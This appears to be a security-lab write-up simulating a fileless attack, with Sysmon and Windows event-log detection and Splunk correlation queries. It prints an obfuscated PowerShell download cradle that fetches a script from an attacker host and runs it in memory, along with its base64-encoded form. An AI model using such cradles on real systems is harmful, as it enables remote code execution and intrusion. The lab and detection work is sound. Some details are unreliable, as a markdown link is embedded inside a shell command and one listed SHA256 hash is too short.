# 04 — Live Attack 3: Fileless Suspicious PowerShell Execution

## Scenario Overview
This exercise simulates a **fileless (in-memory) attack** where an attacker spawns an obfuscated PowerShell download cradle from `cmd.exe` on `WIN10`, pulls a remote script (`payload.ps1`) from `192.168.56.104:8080`, and executes it directly in RAM via `Invoke-Expression` (`IEX`) without writing the script to disk.

- **MITRE ATT&CK Mapping:** `T1059.001` (PowerShell), `T1027` (Obfuscated Files or Information), `T1105` (Ingress Tool Transfer), `T1033` (System Owner/User Discovery)
- **Full Escalation Ticket:** [`incident-reports/INC-2026-004-true-positive.md`](../incident-reports/INC-2026-004-true-positive.md)

---

## 1. Attacker Staging (Kali Linux — `192.168.56.104`)

### 1.1 Create In-Memory Reconnaissance Payload & Start HTTP Server
```bash
echo 'whoami; Write-Host "Simulated Fileless Payload Executed"' > payload.ps1
python3 -m http.server 8080
```

### 1.2 Encode Fileless Download Cradle (`IEX`)
```bash
echo -n "IEX (New-Object Net.WebClient).DownloadString('[http://192.168.56.104:8080/payload.ps1](http://192.168.56.104:8080/payload.ps1)')" \
  | iconv -f UTF-8 -t UTF-16LE \
  | base64 -w 0; echo
```

Generated Base64 payload:
```text
SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADUANgAuADEAMAA0ADoAOAAwADgAMAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA
```

---

## 2. Execution on Victim (`WIN10`)

Executed from `cmd.exe` under `WIN10\testuser`:

```cmd
powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADUANgAuADEAMAA0ADoAOAAwADgAMAAvAHAAYQB5AGwAbwBhAGQALgBwAHMAMQAnACkA
```

**Observed Output on `WIN10`:**
```text
win10\testuser
Simulated Fileless Payload Executed
```

**Observed HTTP Log on Kali (`192.168.56.104:8080`):**
```text
192.168.56.101 - - [09/Dec/2026 14:40:35] "GET /payload.ps1 HTTP/1.1" 200 -
192.168.56.101 - - [09/Dec/2026 14:40:39] "GET /payload.ps1 HTTP/1.1" 200 -
```

![Kali Payload Delivery and Windows 10 Fileless Execution](../assets/images/18-fileless-execution-kali-win10.png)

---

## 3. Telemetry Comparison: Windows Security (`4688`) vs. Sysmon (`1`)

Before executing the attack, Windows Process Creation auditing (`Event ID 4688`) and command-line logging (`ProcessCreationIncludeCmdLine_Enabled = 1`) were enabled on `WIN10` to compare native OS auditing against Sysmon telemetry.

| Forensic Capability | Windows Security (`Event ID 4688`) | Sysmon (`Event ID 1`) |
| :--- | :--- | :--- |
| Basic process creation & PID | Yes (`NewProcessName`, `NewProcessId`) | Yes (`Image`, `ProcessId`) |
| User & Logon ID context | Yes (`SubjectUserName`, `SubjectLogonId`) | Yes (`User`, `LogonId`, `LogonGuid`) |
| Command-line arguments | Only if `ProcessCreationIncludeCmdLine_Enabled = 1` | Enabled by default (`CommandLine`, `ParentCommandLine`) |
| Full parent executable path | Yes (`ParentProcessName`) | Yes (`ParentImage`, `ParentProcessGuid`, `ParentUser`) |
| Cryptographic file hashes (SHA256) | No | **Yes (`Hashes`)** |
| Integrity level & OriginalFileName | MandatoryLabel SID only | **Yes (`IntegrityLevel`, `OriginalFileName`, `Company`)** |

![Windows Event Viewer Event ID 4688](../assets/images/19-win10-eventviewer-4688.png)
![Windows Event Viewer Sysmon Event ID 1](../assets/images/20-win10-eventviewer-sysmon-eid1.png)

---

## 4. Dual-Index Correlation in Splunk

Correlating both `index=sysmon` (`EventCode=1`) and `index=windows` (`EventCode=4688`) in a single timeline:

```spl
(index=sysmon OR index=windows) (EventCode=1 OR EventCode=4688) "*-enc*"
| sort _time
| table _time, index, EventCode, ParentImage, Image, CommandLine, Hashes
```

![Splunk Dual-Index Correlation EID 1 and 4688](../assets/images/21-splunk-dual-index-correlation.png)

### Reconstructed Process Tree (`INC-2026-004` Run)

```text
C:\Windows\System32\cmd.exe (PID: 188 / 0xbc)
└── C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe (PID: 7792 / 0x1e70)
    │   CommandLine: powershell -enc SQBFAFgA...
    ├── C:\Windows\System32\whoami.exe (PID: 1500)
    └── C:\Windows\System32\conhost.exe
```

*(Note: Because the simulation was executed multiple times during lab verification, exact PIDs vary between runs—for example, `cmd.exe → powershell.exe (PID 7792) → whoami.exe (PID 1500)` in the primary `INC-2026-004` investigation run vs. `powershell.exe (PID 8288) → whoami.exe (PID 1388)` in an earlier Event Viewer check.)*

![Process Tree and Telemetry Comparison Diagram](../assets/images/22-process-tree-summary.png)

### Captured Binary Hashes (SHA256 — Abused Windows LOLBins)
- **`powershell.exe`:** `9785001B0DCF755EDDB8AF294A373C0B87B2498660F724E76C4D53F9C217C7A3`
- **`whoami.exe`:** `1D4902A04D99E8CCBFE7085E6315595FEE397449D386453F6C452AE40788743`

> *Analyst Note:* Both binaries are legitimate, signed Microsoft system utilities (Living-off-the-Land Binaries / LOLBins). Their SHA256 hashes confirm binary integrity (no masquerading/trojanization) and **must not** be globally blocked via EDR hash deny-lists.
